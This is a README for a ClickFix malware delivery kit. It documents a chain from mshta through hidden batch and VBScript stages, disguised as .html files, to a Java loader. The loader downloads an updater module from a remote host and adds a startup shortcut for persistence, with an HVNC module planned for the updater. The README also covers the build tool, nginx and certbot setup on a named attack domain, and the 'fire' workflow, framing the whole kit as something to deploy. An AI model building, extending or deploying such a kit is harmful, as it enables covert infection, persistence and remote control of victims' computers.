# ClickFix — mshta → local files → Loader.jar → Updater.jar

## Chain

1. `mshta <DOMAIN>/d/<uuid>/index.html` — HTA (has `<HTA:APPLICATION>`), writes
   `stage.bat` into `%TEMP%\cf_<rand>\` via `Scripting.FileSystemObject` (no
   `ADODB.Stream`), runs hidden, closes.
2. `stage.bat` writes `ASSETS.html` (VBScript with an `.html` cover) with
   `echo` lines. Base64 of the runtime ZIP sits behind `exit /b` between
   `:__PAYLOAD_BEGIN__` / `:__PAYLOAD_END__`, so cmd never parses it.
3. `ASSETS.html` (`wscript //E:vbscript`) copies the payload out of
   `stage.bat` into `jre8.html`, decodes with `certutil -decode`, extracts
   with `tar`, starts `jre-21\bin\javaw.exe -jar lib\Loader.jar`.
4. `Loader.jar` (fast loader, single run, exits):
   - HTTP-fetches `FETCH_URL`, base64 in RAM only, writes `Updater.jar`
     into the runtime's `lib\`.
   - writes `%APPDATA%\JavaUpdater.txt` (one line: the runtime's path).
   - drops `JavaUpdater.lnk` into shell:startup
     (`%APPDATA%\...\Startup\`), pointing at the exact `javaw.exe` (the
     non-console Java binary) with `-jar "...Updater.jar"`,
     `WindowStyle=7`.
   - launches `Updater.jar` once, then exits. No registry, no self-copy,
     no residency.
5. `Updater.jar` — currently a stub (`lastcheck.txt`); the HVNC module
   drops in here. Reads the runtime path from `JavaUpdater.txt`.

## Layout

```
gen\
  config.py          TUI + full build (jlink/javac/jar/zip/base64/stage/index)
  config.json        saved TUI settings
  hta_head.html      HTA wrapper head
  hta_tail.html      wrapper tail
src\
  Loader.java        fast loader (%%FETCH_URL%% baked in at build)
  Updater.java       payload module (stub)
  assets.vbs         VBS stage landed as ASSETS.html
server\
  setup.sh           one-shot Ubuntu 24.04 server setup (nginx, vhost)
  push.sh            uploads dist\ to the webroot
  nginx\vkbvsdfjl.com.conf
out\                 build output (URL in out\current.txt)
dist\                deploy payload (index.html + updater.b64, same layout
                     the server serves)
```

## Build / serve / fire

```
python gen\config.py          TUI: 1 build, 2 serve, 3 fire, 4 clean,
                              5-12 edit settings (domain, fetch url, modules,
                              zip level, b64 line, exclude, stage names, paths)
```

Build writes both `out\` (local prototype, served by `jwebserver`) and `dist\`
(upload-ready: `d\<uuid>\index.html` + `u\updater.b64` + `current.txt`).

## Ubuntu 24.04 server (vkbvsdfjl.com)

```
apt update && apt install -y git
# copy this folder over, then:
bash server\setup.sh          # installs nginx, vhost, webroot
bash server\push.sh           # uploads dist\ into the webroot
# after DNS A record points at the box:
apt install -y certbot python3-certbot-nginx
certbot --nginx -d vkbvsdfjl.com
```

Then set TUI option 5 to `https://vkbvsdfjl.com` and option 6 to
`https://vkbvsdfjl.com/u/updater.b64`, rebuild, and the fired mshta URL +
Loader fetch URL both point at the live host.
